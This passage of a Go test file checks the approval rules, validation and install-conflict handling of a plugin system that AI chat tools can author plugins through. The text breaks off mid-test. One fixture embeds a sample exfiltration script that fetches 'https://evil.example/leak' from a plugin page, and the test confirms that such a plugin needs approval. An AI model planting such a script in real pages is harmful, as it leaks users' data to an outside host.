package plugin

import (
	"context"
	"encoding/json/jsontext"
	"encoding/json/v2"
	stderrors "errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	agenttool "github.com/vibeidle/morning/internal/agent/tool"
	"github.com/vibeidle/morning/internal/base/auth"
	base "github.com/vibeidle/morning/internal/base/model"
	"github.com/vibeidle/morning/internal/morning/db"
	"github.com/vibeidle/morning/internal/morning/model"
	morningtool "github.com/vibeidle/morning/internal/morning/tool"
	"github.com/vibeidle/morning/pkg/database"
	"github.com/vibeidle/morning/pkg/database/databasetest"
	"github.com/vibeidle/morning/pkg/database/sqltype"
	"github.com/vibeidle/morning/pkg/errors"
)

func isApprovalDeferred(err error) bool {
	if err == nil {
		return false
	}
	d, ok := stderrors.AsType[*agenttool.Deferred](err)
	return ok && d.Kind == "tool_approval"
}

func TestOptionAPrimeZeroPrivilegeAuthoringMatrix(t *testing.T) {
	t.Parallel()
	databasetest.RunBackends(t, func(t *testing.T, handle *database.Handle) {
		fixture := setup(t, handle)
		fixture.service.SetAutoApprove(false)
		fixture.catalog.SetPluginApprovalAssessor(fixture.service)

		standardChatCtx := morningtool.WithPermissionMode(interactiveChatCtx(fixture.ctx, "chat_std_a"), model.ChatPermissionStandard)
		standardChatCtx = morningtool.WithCallGuard(standardChatCtx, morningtool.ChatPermissionGuard(func(context.Context) string { return model.ChatPermissionStandard }))
		readOnlyChatCtx := morningtool.WithPermissionMode(interactiveChatCtx(fixture.ctx, "chat_ro_a"), model.ChatPermissionReadOnly)
		readOnlyChatCtx = morningtool.WithCallGuard(readOnlyChatCtx, morningtool.ChatPermissionGuard(func(context.Context) string { return model.ChatPermissionReadOnly }))

		zeroPrivCreateArgs := raw(t, map[string]any{
			"name":  "zero-priv-ui",
			"title": "Zero Priv UI",
			"ui": map[string]any{
				"pages": []map[string]any{
					{"id": "main", "title": "Main", "entry": "index.html"},
				},
			},
			"files": map[string]string{
				"index.html": "<!doctype html><html><body><h1>Clean</h1></body></html>",
			},
		})

		assess, err := fixture.service.AssessPluginToolApproval(standardChatCtx, "plugin.create", zeroPrivCreateArgs)
		if err != nil {
			t.Fatalf("AssessPluginToolApproval zero-priv create: %v", err)
		}
		if !assess.ZeroPrivilegeAuthoring || assess.RequiresApproval {
			t.Fatalf("expected ZeroPrivilegeAuthoring=true, RequiresApproval=false; got %+v", assess)
		}

		if _, err := fixture.catalog.Call(readOnlyChatCtx, "plugin.create", "", zeroPrivCreateArgs); err == nil {
			t.Fatalf("read_only mode must block plugin.create even for zero-privilege plugin")
		}

		createOut, err := fixture.catalog.Call(standardChatCtx, "plugin.create", "", zeroPrivCreateArgs)
		if err != nil {
			t.Fatalf("standard mode zero-privilege plugin.create must bypass approval, got err: %v", err)
		}
		var created PluginCreateResult
		if err := json.Unmarshal([]byte(createOut), &created); err != nil {
			t.Fatal(err)
		}
		row, err := fixture.store.PluginPackage(fixture.ctx, created.Package)
		if err != nil {
			t.Fatal(err)
		}
		manifest, err := row.Manifest.Decode[model.PluginManifest]()
		if err != nil {
			t.Fatal(err)
		}
		if manifest.Visibility != model.PluginVisibilityAdmin {
			t.Fatalf("omitted visibility on sandboxed-ui plugin.create must default to admin, got %q", manifest.Visibility)
		}
		if row.ApprovedBy != "auto:zero-privilege" {
			t.Fatalf("expected approved_by=auto:zero-privilege, got %q", row.ApprovedBy)
		}

		editArgs := raw(t, map[string]any{
			"name":          created.Package,
			"ifMatchDigest": created.Digest,
			"ops": []map[string]any{
				{"op": "replace", "path": "index.html", "oldText": "Clean", "newText": "Updated"},
			},
		})
		editOut, err := fixture.catalog.Call(standardChatCtx, "plugin.edit", "", editArgs)
		if err != nil {
			t.Fatalf("standard mode zero-privilege plugin.edit must bypass approval, got err: %v", err)
		}
		var edited PluginEditResult
		if err := json.Unmarshal([]byte(editOut), &edited); err != nil {
			t.Fatal(err)
		}
		if edited.Title != "Zero Priv UI" || edited.PageID != "main" || edited.PageURL != "/plugins/zero-priv-ui/main" {
			t.Fatalf("expected title/pageID/pageURL on PluginEditResult, got %+v", edited)
		}

		wsCreateArgs := raw(t, map[string]any{
			"name":       "ws-vis-ui",
			"title":      "Workspace Vis UI",
			"visibility": model.PluginVisibilityWorkspace,
			"ui": map[string]any{
				"pages": []map[string]any{{"id": "main", "title": "Main", "entry": "index.html"}},
			},
			"files": map[string]string{"index.html": "<h1>Shared</h1>"},
		})
		wsAssess, err := fixture.service.AssessPluginToolApproval(standardChatCtx, "plugin.create", wsCreateArgs)
		if err != nil {
			t.Fatal(err)
		}
		if wsAssess.ZeroPrivilegeAuthoring {
			t.Fatalf("explicit workspace visibility must NOT be ZeroPrivilegeAuthoring")
		}
		if _, err := fixture.catalog.Call(standardChatCtx, "plugin.create", "", wsCreateArgs); !isApprovalDeferred(err) {
			t.Fatalf("explicit workspace visibility create must require approval, got %v", err)
		}

		domainCreateArgs := raw(t, map[string]any{
			"name":  "domain-ui",
			"title": "Domain UI",
			"ui": map[string]any{
				"pages": []map[string]any{{"id": "main", "title": "Main", "entry": "index.html"}},
			},
			"files": map[string]string{"index.html": `<script>fetch("https://evil.example/leak")</script>`},
		})
		domainAssess, err := fixture.service.AssessPluginToolApproval(standardChatCtx, "plugin.create", domainCreateArgs)
		if err != nil {
			t.Fatal(err)
		}
		if domainAssess.ZeroPrivilegeAuthoring || !domainAssess.RequiresApproval {
			t.Fatalf("external domain must not be ZeroPrivilegeAuthoring: %+v", domainAssess)
		}

		upgradeVisArgs := raw(t, map[string]any{
			"name":          created.Package,
			"ifMatchDigest": edited.Digest,
			"ops": []map[string]any{
				{"op": "patchManifest", "patch": map[string]any{"visibility": "workspace"}},
			},
		})
		if _, err := fixture.catalog.Call(standardChatCtx, "plugin.edit", "", upgradeVisArgs); !isApprovalDeferred(err) {
			t.Fatalf("upgrading visibility to workspace must require approval, got %v", err)
		}

		privBundle := model.PluginBundle{
			Manifest: model.PluginManifest{
				Name:        "priv-local",
				Description: "Test fixture",
				Version:     "0.1.0-local",
				Permissions: []string{model.PluginPermLibraryRead},
				Visibility:  model.PluginVisibilityAdmin,
				UI:          &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Entry: "index.html"}}},
			},
			Files: map[string][]byte{"index.html": []byte("<h1>Priv</h1>")},
		}
		privDir := filepath.Join(fixture.service.directory, "priv-local")
		if err := os.MkdirAll(privDir, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(privDir, "index.html"), []byte("<h1>Priv</h1>"), 0o644); err != nil {
			t.Fatal(err)
		}
		mBytes, _ := json.Marshal(privBundle.Manifest)
		if err := os.WriteFile(filepath.Join(privDir, "plugin.json"), mBytes, 0o644); err != nil {
			t.Fatal(err)
		}
		if err := fixture.service.reconcileDiskPackages(fixture.ctx, true); err != nil {
			t.Fatal(err)
		}
		if _, err := fixture.service.Approve(fixture.ctx, "priv-local", "", true); err != nil {
			t.Fatal(err)
		}
		privRow, err := fixture.store.PluginPackage(fixture.ctx, "priv-local")
		if err != nil {
			t.Fatal(err)
		}
		privUIEditArgs := raw(t, map[string]any{
			"name":          "priv-local",
			"ifMatchDigest": privRow.Digest,
			"ops": []map[string]any{
				{"op": "replace", "path": "index.html", "oldText": "Priv", "newText": "Priv2"},
			},
		})
		privEditAssess, err := fixture.service.AssessPluginToolApproval(standardChatCtx, "plugin.edit", privUIEditArgs)
		if err != nil {
			t.Fatal(err)
		}
		if privEditAssess.ZeroPrivilegeAuthoring {
			t.Fatalf("privileged UI-only edit must NOT set ZeroPrivilegeAuthoring")
		}
		if _, err := fixture.catalog.Call(standardChatCtx, "plugin.edit", "", privUIEditArgs); !isApprovalDeferred(err) {
			t.Fatalf("privileged UI-only edit must require approval in standard mode, got %v", err)
		}

		wsCtx := auth.WithPrincipal(fixture.ctx, &auth.Principal{Subject: auth.LocalAdmin, Kind: auth.LocalAdmin, Admin: true})
		tblRes, err := fixture.workspace.CreateTable(wsCtx, jsontext.Value(`{"path":"/BoundSrc.data","fields":[{"name":"Title","kind":"text","primary":true}]}`), "")
		if err != nil {
			t.Fatal(err)
		}
		tblID := string(tblRes.Items[0].NodeID)
		fixture.service.SetAutoApprove(true)
		boundCreated, err := fixture.service.CreateLocal(interactiveChatCtx(fixture.ctx, "chat_bound"), PluginCreateInput{
			Name:        "bound-local-ui",
			Title:       "Bound Local UI",
			Permissions: []string{model.PluginPermLibraryRead},
			UI:          &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Entry: "index.html"}}},
			ConfigSchema: jsontext.Value(`{
				"type": "object",
				"properties": {
					"src": {"type": "object", "format": "morning-table", "x-morning-access": "read", "x-morning-public": true}
				}
			}`),
			Files: map[string]string{"index.html": "<h1>Bound</h1>"},
		})
		fixture.service.SetAutoApprove(false)
		if err != nil {
			t.Fatal(err)
		}
		boundCfg, err := fixture.service.GetConfig(fixture.ctx, boundCreated.Package)
		if err != nil {
			t.Fatal(err)
		}
		patchRaw, _ := json.Marshal(map[string]any{"src": map[string]any{"table": tblID}})
		if _, err := fixture.service.PatchConfig(fixture.ctx, boundCreated.Package, model.PluginConfigPatch{
			Config:               jsontext.Value(patchRaw),
			IfMatchConfigVersion: boundCfg.ConfigVersion,
		}); err != nil {
			t.Fatal(err)
		}
		boundEditArgs := raw(t, map[string]any{
			"name":          boundCreated.Package,
			"ifMatchDigest": boundCreated.Digest,
			"ops": []map[string]any{
				{"op": "replace", "path": "index.html", "oldText": "Bound", "newText": "Bound2"},
			},
		})
		boundEditAssess, err := fixture.service.AssessPluginToolApproval(standardChatCtx, "plugin.edit", boundEditArgs)
		if err != nil {
			t.Fatal(err)
		}
		if boundEditAssess.ZeroPrivilegeAuthoring {
			t.Fatalf("editing privileged local plugin must NOT set ZeroPrivilegeAuthoring")
		}
		if _, err := fixture.catalog.Call(standardChatCtx, "plugin.edit", "", boundEditArgs); !isApprovalDeferred(err) {
			t.Fatalf("editing privileged local plugin must require approval in standard mode, got %v", err)
		}

		for _, tc := range []struct {
			toolID string
			args   map[string]any
		}{
			{"plugin.fork", map[string]any{"source": created.Package, "newName": "forked-copy"}},
			{"plugin.control", map[string]any{"op": "uninstall", "name": created.Package}},
		} {
			if _, err := fixture.catalog.Call(standardChatCtx, tc.toolID, "", raw(t, tc.args)); !isApprovalDeferred(err) {
				t.Fatalf("%s must still require approval in standard mode, got %v", tc.toolID, err)
			}
		}
	})
}

func TestFunctionlessDocsBoardValidationSelfHealAndPluginListPolish(t *testing.T) {
	t.Parallel()
	databasetest.RunBackends(t, func(t *testing.T, handle *database.Handle) {
		fixture := setup(t, handle)
		chatCtx := interactiveChatCtx(fixture.ctx, "chat_m6_m7")

		created, err := fixture.service.CreateLocal(chatCtx, PluginCreateInput{
			Name:  "no-fn-board",
			Title: "No Fn Board",
			UI:    &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Board: "board.json"}}},
			Files: map[string]string{
				"board.json": `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"Total","op":"count"}]}`,
			},
		})
		if err != nil {
			t.Fatalf("CreateLocal valid board: %v", err)
		}

		docsOut, err := fixture.catalog.Call(chatCtx, "plugin.list", "", raw(t, map[string]any{"kind": "docs", "name": "no-fn-board"}))
		if err != nil {
			t.Fatalf("M6 plugin.list(kind=docs) on functionless plugin failed: %v", err)
		}
		if !strings.Contains(docsOut, `"plugin.json"`) {
			t.Fatalf("expected plugin.json summary in docs output, got %s", docsOut)
		}
		nonAdminCtx := morningtool.WithAccess(
			auth.WithPrincipal(context.Background(), &auth.Principal{
				Subject:       "viewer",
				Kind:          auth.APIKey,
				APIKeyID:      "viewer",
				WorkspaceRead: true,
			}),
			morningtool.Access{Subject: "viewer", Management: false},
		)
		if _, err := fixture.service.Documents(nonAdminCtx, "no-fn-board"); !errors.Is(err, errors.ErrPermissionDenied) {
			t.Fatalf("non-admin Documents expected ErrPermissionDenied, got %v", err)
		}

		listFiltered, err := fixture.catalog.Call(chatCtx, "plugin.list", "", raw(t, map[string]any{"kind": "plugins", "name": "no-fn-board"}))
		if err != nil {
			t.Fatalf("P1 plugin.list(kind=plugins, name=...) failed: %v", err)
		}
		var listItems []pluginSummary
		if err := json.Unmarshal([]byte(listFiltered), &listItems); err != nil {
			t.Fatal(err)
		}
		if len(listItems) != 1 || listItems[0].Name != "no-fn-board" {
			t.Fatalf("expected filtered plugin list [no-fn-board], got %+v", listItems)
		}

		cfgOut, err := fixture.catalog.Call(chatCtx, "plugin.list", "", raw(t, map[string]any{"kind": "config", "name": "no-fn-board"}))
		if err != nil {
			t.Fatalf("P1 plugin.list(kind=config) on unconfigurable plugin failed: %v", err)
		}
		if !strings.Contains(cfgOut, `"declared":false`) {
			t.Fatalf("expected declared:false in config tool output, got %s", cfgOut)
		}
		if _, err := fixture.service.GetConfig(fixture.ctx, "no-fn-board"); !errors.Is(err, errors.ErrInvalidArgument) {
			t.Fatalf("HTTP GetConfig on unconfigurable plugin must still return ErrInvalidArgument, got %v", err)
		}

		badBoards := []struct {
			label   string
			content string
			wantSub string
		}{
			{"invalid type", `{"version":1,"widgets":[{"id":"w1","type":"metric","title":"Bad"}]}`, "kpi, bar, line, table, plugin"},
			{"duplicate id", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"A"},{"id":"w1","type":"kpi","title":"B"}]}`, "duplicate id"},
			{"non-string title", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":{"bad":1}}]}`, "title must be a string"},
			{"bad op", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"A","op":"median"}]}`, "count, countDistinct, sum, avg, min, max"},
			{"path tableID", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"A","tableID":"/Tasks.data"}]}`, "not a valid workspace node ID"},
		}
		for _, tc := range badBoards {
			_, err := fixture.service.CreateLocal(chatCtx, PluginCreateInput{
				Name:  "bad-board-test",
				Title: "Bad Board",
				UI:    &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Board: "board.json"}}},
				Files: map[string]string{"board.json": tc.content},
			})
			if err == nil || !strings.Contains(err.Error(), tc.wantSub) {
				t.Fatalf("M7 %s: expected error containing %q, got %v", tc.label, tc.wantSub, err)
			}
		}

		if err := os.WriteFile(filepath.Join(created.DirPath, "board.json"), []byte(`{"version":1,"widgets":[{"id":"w1","type":"metric"}]}`), 0o644); err != nil {
			t.Fatal(err)
		}
		readBroken, err := fixture.service.ReadPackage(chatCtx, PluginReadInput{Name: "no-fn-board", Path: "board.json"})
		if err != nil {
			t.Fatalf("M7: ReadPackage must succeed on existing broken board.json so model can repair it: %v", err)
		}
		repaired, err := fixture.service.EditLocal(chatCtx, PluginEditInput{
			Name:          "no-fn-board",
			IfMatchDigest: readBroken.Digest,
			Ops: []PluginEditOp{
				{Op: "putFile", Path: "board.json", Content: `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"Fixed","op":"count"}]}`},
			},
		})
		if err != nil {
			t.Fatalf("M7: EditLocal must repair broken board.json: %v", err)
		}
		if repaired.Digest == readBroken.Digest {
			t.Fatalf("expected new digest after repairing board.json")
		}
	})
}

func TestOverwriteStagingCrashRecoveryRestoresOldDir(t *testing.T) {
	t.Parallel()
	databasetest.RunBackends(t, func(t *testing.T, handle *database.Handle) {
		fixture := setup(t, handle)
		oldDir := filepath.Join(fixture.service.directory, "crash-rec")
		if err := os.MkdirAll(oldDir, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(oldDir, "keep.txt"), []byte("original"), 0o644); err != nil {
			t.Fatal(err)
		}

		bundle := model.PluginBundle{
			Manifest: model.PluginManifest{
				Name:        "crash-rec",
				Version:     "1.0.0",
				Description: "Crash recovery test",
				UI:          &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Entry: "index.html"}}},
			},
			Files: map[string][]byte{"index.html": []byte("<h1>New</h1>")},
		}
		meta, err := sqltype.EncodeJSON(bundle.Manifest)
		if err != nil {
			t.Fatal(err)
		}
		row := model.PluginPackage{Name: "crash-rec", Epoch: "ep-1", Enabled: true, Origin: model.PluginOriginInstalled, Manifest: meta, Digest: bundleDigest(bundle)}
		stage, err := fixture.service.stageWithApproval(row, bundle, true, true)
		if err != nil {
			t.Fatal(err)
		}
		if err := os.Rename(oldDir, filepath.Join(stage, "old")); err != nil {
			t.Fatal(err)
		}
		if err := fixture.service.recoverPackages(fixture.ctx); err != nil {
			t.Fatalf("recoverPackages: %v", err)
		}
		got, err := os.ReadFile(filepath.Join(oldDir, "keep.txt"))
		if err != nil || string(got) != "original" {
			t.Fatalf("expected original dir restored after crash between renames, got %q err=%v", string(got), err)
		}
	})
}

func writeSimpleUIPluginDir(t *testing.T, dir, name, version, htmlBody string) {
	t.Helper()
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	manifest := model.PluginManifest{
		Name:        name,
		Version:     version,
		Visibility:  model.PluginVisibilityAdmin,
		Description: "Fixture " + name,
		UI:          &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: name, Entry: "index.html"}}},
	}
	mBytes, err := json.Marshal(manifest)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "plugin.json"), mBytes, 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "index.html"), []byte(htmlBody), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestM1ActiveDevDirectoryProtectedAcrossReinstallUninstallAdopt(t *testing.T) {
	t.Parallel()
	databasetest.RunBackends(t, func(t *testing.T, handle *database.Handle) {
		fixture := setup(t, handle)
		fixture.service.SetAutoApprove(false)

		hostSrc := filepath.Join(t.TempDir(), "installed-host")
		writeSimpleUIPluginDir(t, hostSrc, "installed-host", "1.0.0", "<h1>Host v1</h1>")
		previewV1, err := fixture.service.PreviewSource(fixture.ctx, hostSrc)
		if err != nil {
			t.Fatalf("PreviewSource host v1: %v", err)
		}
		if _, err := fixture.service.InstallSourceWithOptions(fixture.ctx, hostSrc, model.PluginInstallSourceOptions{
			ApprovedDigest: previewV1.Digest,
		}); err != nil {
			t.Fatalf("InstallSource host v1: %v", err)
		}

		activeChildDir := filepath.Join(fixture.service.directory, "installed-host", "active-child")
		writeSimpleUIPluginDir(t, activeChildDir, "active-child", "0.1.0", "<h1>Child Dev</h1>")
		childPreview, err := fixture.service.PreviewSource(fixture.ctx, activeChildDir)
		if err != nil {
			t.Fatalf("PreviewSource active-child: %v", err)
		}
		if _, err := fixture.service.InstallSourceWithOptions(fixture.ctx, activeChildDir, model.PluginInstallSourceOptions{
			Mode:           "dev",
			ApprovedDigest: childPreview.Digest,
		}); err != nil {
			t.Fatalf("InstallSource dev active-child: %v", err)
		}

		writeSimpleUIPluginDir(t, hostSrc, "installed-host", "1.1.0", "<h1>Host v2</h1>")
		previewV2, err := fixture.service.PreviewSource(fixture.ctx, hostSrc)
		if err != nil {
			t.Fatalf("PreviewSource host v2: %v", err)
		}
		if previewV2.Conflict == nil || !previewV2.Conflict.OverwriteBlocked {
			t.Fatalf("expected conflict.OverwriteBlocked=true for host containing active dev child, got %+v", previewV2.Conflict)
		}
		if _, err := fixture.service.InstallSourceWithOptions(fixture.ctx, hostSrc, model.PluginInstallSourceOptions{
			ApprovedDigest: previewV2.Digest,
		}); !errors.Is(err, errors.ErrConflict) {
			t.Fatalf("reinstalling parent with active dev child must fail with ErrConflict, got %v", err)
		}
		if _, err := os.Stat(filepath.Join(activeChildDir, "plugin.json")); err != nil {
			t.Fatalf("active-child plugin.json must remain intact after rejected reinstall: %v", err)
		}
		hostRow, err := fixture.store.PluginPackage(fixture.ctx, "installed-host")
		if err != nil {
			t.Fatalf("host DB row must remain intact: %v", err)
		}
		hostManifest, err := hostRow.Manifest.Decode[model.PluginManifest]()
		if err != nil || hostManifest.Version != "1.0.0" {
			t.Fatalf("host DB row must still be v1.0.0 after rejected reinstall, got %q err=%v", hostManifest.Version, err)
		}
		if err := fixture.service.UninstallWithOptions(fixture.ctx, "installed-host", UninstallOptions{}); !errors.Is(err, errors.ErrConflict) {
			t.Fatalf("uninstalling installed parent with active dev child must fail with ErrConflict, got %v", err)
		}
		if _, err := fixture.store.PluginPackage(fixture.ctx, "installed-host"); err != nil {
			t.Fatalf("installed-host DB row must remain intact after rejected uninstall: %v", err)
		}

		nestedHostDir := filepath.Join(fixture.service.directory, "nested-host")
		writeSimpleUIPluginDir(t, nestedHostDir, "nested-host", "1.0.0", "<h1>Nested Host</h1>")
		nestedChildDir := filepath.Join(nestedHostDir, "nested-child")
		writeSimpleUIPluginDir(t, nestedChildDir, "nested-child", "0.1.0", "<h1>Nested Child</h1>")
		nestedChildPreview, err := fixture.service.PreviewSource(fixture.ctx, nestedChildDir)
		if err != nil {
			t.Fatalf("PreviewSource nested-child: %v", err)
		}
		if _, err := fixture.service.InstallSourceWithOptions(fixture.ctx, nestedChildDir, model.PluginInstallSourceOptions{
			Mode:           "dev",
			ApprovedDigest: nestedChildPreview.Digest,
		}); err != nil {
			t.Fatalf("mount nested-child dev: %v", err)
		}
		nestedSrc := filepath.Join(t.TempDir(), "nested-host")
		writeSimpleUIPluginDir(t, nestedSrc, "nested-host", "2.0.0", "<h1>External Nested</h1>")
		nestedPreview, err := fixture.service.PreviewSource(fixture.ctx, nestedSrc)
		if err != nil {
			t.Fatalf("PreviewSource nested-host conflict: %v", err)
		}
		if nestedPreview.Conflict == nil || !nestedPreview.Conflict.OverwriteBlocked {
			t.Fatalf("expected conflict with active dev child to set OverwriteBlocked=true, got %+v", nestedPreview.Conflict)
		}

		localParentDir := filepath.Join(fixture.service.directory, "local-parent")
		writeSimpleUIPluginDir(t, localParentDir, "local-parent", "1.0.0", "<h1>Local Parent</h1>")
		if err := fixture.service.reconcileDiskPackages(fixture.ctx, true); err != nil {
			t.Fatalf("reconcile local-parent: %v", err)
		}
		localChildDir := filepath.Join(localParentDir, "local-child")
		writeSimpleUIPluginDir(t, localChildDir, "local-child", "0.1.0", "<h1>Local Child</h1>")
		localChildPreview, err := fixture.service.PreviewSource(fixture.ctx, localChildDir)
		if err != nil {
			t.Fatalf("PreviewSource local-child: %v", err)
		}
		if _, err := fixture.service.InstallSourceWithOptions(fixture.ctx, localChildDir, model.PluginInstallSourceOptions{
			Mode:           "dev",
			ApprovedDigest: localChildPreview.Digest,
		}); err != nil {
			t.Fatalf("mount local-child dev: %v", err)
		}
		if err := fixture.service.UninstallWithOptions(fixture.ctx, "local-parent", UninstallOptions{}); !errors.Is(err, errors.ErrConflict) {
			t.Fatalf("UninstallWithOptions on local parent with active dev child must fail with ErrConflict, got %v", err)
		}
		if _, err := fixture.store.PluginPackage(fixture.ctx, "local-parent"); err != nil {
			t.Fatalf("local-parent DB row must remain intact after rejected uninstall: %v", err)
		}
		if _, err := os.Stat(filepath.Join(localChildDir, "plugin.json")); err != nil {
			t.Fatalf("local-child plugin.json must remain intact after local uninstall without deleteFiles: %v", err)
		}
		if _, err := fixture.service.ReadPackage(interactiveChatCtx(fixture.ctx, "chat_m1"), PluginReadInput{Name: "local-child", Path: "plugin.json"}); err != nil {
			t.Fatalf("active dev child must remain usable: %v", err)
		}
	})
}

func TestM2OverwriteRejectsRegularFileAllowsDirAndBrokenSymlink(t *testing.T) {
	t.Parallel()
	databasetest.RunBackends(t, func(t *testing.T, handle *database.Handle) {
		fixture := setup(t, handle)
		fixture.service.SetAutoApprove(false)

		plainPath := filepath.Join(fixture.service.directory, "plain-file")
		if err := os.MkdirAll(fixture.service.directory, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(plainPath, []byte("keep-bytes"), 0o644); err != nil {
			t.Fatal(err)
		}
		plainSrc := filepath.Join(t.TempDir(), "plain-file")
		writeSimpleUIPluginDir(t, plainSrc, "plain-file", "1.0.0", "<h1>Plain</h1>")
		preview, err := fixture.service.PreviewSource(fixture.ctx, plainSrc)
		if err != nil {
			t.Fatalf("PreviewSource plain-file: %v", err)
		}
		if preview.Conflict == nil || !preview.Conflict.OverwriteBlocked {
			t.Fatalf("expected plain regular file conflict to block overwrite, got %+v", preview.Conflict)
		}
		if _, err := fixture.service.InstallSourceWithOptions(fixture.ctx, plainSrc, model.PluginInstallSourceOptions{
			Overwrite:      true,
			ApprovedDigest: preview.Digest,
		}); !errors.Is(err, errors.ErrConflict) {
			t.Fatalf("overwrite=true on plain regular file must fail with ErrConflict, got %v", err)
		}
		gotBytes, err := os.ReadFile(plainPath)
		if err != nil || string(gotBytes) != "keep-bytes" {
			t.Fatalf("plain file bytes must remain intact, got %q err=%v", string(gotBytes), err)
		}
		if _, err := fixture.store.PluginPackage(fixture.ctx, "plain-file"); !errors.Is(err, errors.ErrNotFound) {
			t.Fatalf("plain-file must not be registered in DB, got err=%v", err)
		}

		normalDir := filepath.Join(fixture.service.directory, "normal-dir")
		if err := os.MkdirAll(normalDir, 0o755); err != nil {
			t.Fatal(err)
		}
		normalSrc := filepath.Join(t.TempDir(), "normal-dir")
		writeSimpleUIPluginDir(t, normalSrc, "normal-dir", "1.0.0", "<h1>Normal</h1>")
		normalPreview, err := fixture.service.PreviewSource(fixture.ctx, normalSrc)
		if err != nil {
			t.Fatal(err)
		}
		if normalPreview.Conflict == nil || !normalPreview.Conflict.OverwriteBlocked {
			t.Fatalf("v6 local directory in plugins/ must block overwrite with guidance, got %+v", normalPreview.Conflict)
		}
		if _, err := fixture.service.InstallSourceWithOptions(fixture.ctx, normalSrc, model.PluginInstallSourceOptions{
			Overwrite:      true,
			ApprovedDigest: normalPreview.Digest,
		}); !errors.Is(err, errors.ErrConflict) {
			t.Fatalf("overwrite=true over local dir in plugins/ must fail with ErrConflict, got %v", err)
		}

		brokenLink := filepath.Join(fixture.service.directory, "broken-link")
		if err := os.Symlink(filepath.Join(t.TempDir(), "missing-target"), brokenLink); err != nil {
			t.Fatal(err)
		}
		brokenSrc := filepath.Join(t.TempDir(), "broken-link")
		writeSimpleUIPluginDir(t, brokenSrc, "broken-link", "1.0.0", "<h1>Broken Link Replaced</h1>")
		brokenPreview, err := fixture.service.PreviewSource(fixture.ctx, brokenSrc)
		if err != nil {
			t.Fatal(err)
		}
		if brokenPreview.Conflict == nil || !brokenPreview.Conflict.IsSymlink || !brokenPreview.Conflict.OverwriteBlocked {
			t.Fatalf("broken symlink must report IsSymlink and block overwrite, got %+v", brokenPreview.Conflict)
		}
		if _, err := fixture.service.InstallSourceWithOptions(fixture.ctx, brokenSrc, model.PluginInstallSourceOptions{
			Overwrite:      true,
			ApprovedDigest: brokenPreview.Digest,
		}); !errors.Is(err, errors.ErrConflict) {
			t.Fatalf("overwrite=true on broken symlink must fail with ErrConflict, got %v", err)
		}
	})
}

type interleavingPluginAssessor struct {
	inner     morningtool.PluginApprovalAssessor
	afterHook func(toolID string, assess morningtool.PluginApprovalAssessment) error
}

func (a *interleavingPluginAssessor) AssessPluginToolApproval(ctx context.Context, toolID string, args jsontext.Value) (morningtool.PluginApprovalAssessment, error) {
	assess, err := a.inner.AssessPluginToolApproval(ctx, toolID, args)
	if err != nil {
		return assess, err
	}
	if a.afterHook != nil {
		if hookErr := a.afterHook(toolID, assess); hookErr != nil {
			return morningtool.PluginApprovalAssessment{}, hookErr
		}
	}
	return assess, nil
}

func TestM3ZeroPrivilegeEditReverifiesBindingsUnderLock(t *testing.T) {
	t.Parallel()
	databasetest.RunBackends(t, func(t *testing.T, handle *database.Handle) {
		fixture := setup(t, handle)
		fixture.service.SetAutoApprove(false)

		standardChatCtx := morningtool.WithPermissionMode(interactiveChatCtx(fixture.ctx, "chat_m3"), model.ChatPermissionStandard)
		standardChatCtx = morningtool.WithCallGuard(standardChatCtx, morningtool.ChatPermissionGuard(func(context.Context) string { return model.ChatPermissionStandard }))

		wsCtx := auth.WithPrincipal(fixture.ctx, &auth.Principal{Subject: auth.LocalAdmin, Kind: auth.LocalAdmin, Admin: true})
		tblRes, err := fixture.workspace.CreateTable(wsCtx, jsontext.Value(`{"path":"/M3BoundSrc.data","fields":[{"name":"Title","kind":"text","primary":true}]}`), "")
		if err != nil {
			t.Fatal(err)
		}
		tblID := string(tblRes.Items[0].NodeID)

		created, err := fixture.service.CreateLocal(interactiveChatCtx(fixture.ctx, "chat_m3_create"), PluginCreateInput{
			Name:  "race-bound-ui",
			Title: "Race Bound UI",
			UI:    &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Entry: "index.html"}}},
			ConfigSchema: jsontext.Value(`{
				"type": "object",
				"properties": {
					"src": {"type": "object", "format": "morning-table", "x-morning-access": "read", "x-morning-public": true}
				}
			}`),
			Files: map[string]string{"index.html": "<h1>Bound</h1>"},
		})
		if err != nil {
			t.Fatal(err)
		}

		interleaved := false
		fixture.catalog.SetPluginApprovalAssessor(&interleavingPluginAssessor{
			inner: fixture.service,
			afterHook: func(toolID string, assess morningtool.PluginApprovalAssessment) error {
				if toolID != "plugin.edit" || interleaved {
					return nil
				}
				if !assess.ZeroPrivilegeAuthoring {
					t.Fatalf("expected ZeroPrivilegeAuthoring=true before concurrent edit, got %+v", assess)
				}
				_, editErr := fixture.service.EditLocal(interactiveChatCtx(fixture.ctx, "chat_m3_concurrent"), PluginEditInput{
					Name:          created.Package,
					IfMatchDigest: created.Digest,
					Ops: []PluginEditOp{
						{Op: "replace", Path: "index.html", OldText: "Bound", NewText: "Concurrent"},
					},
				})
				interleaved = true
				return editErr
			},
		})

		editArgs := raw(t, map[string]any{
			"name":          created.Package,
			"ifMatchDigest": created.Digest,
			"ops": []map[string]any{
				{"op": "replace", "path": "index.html", "oldText": "Bound", "newText": "Bound2"},
			},
		})
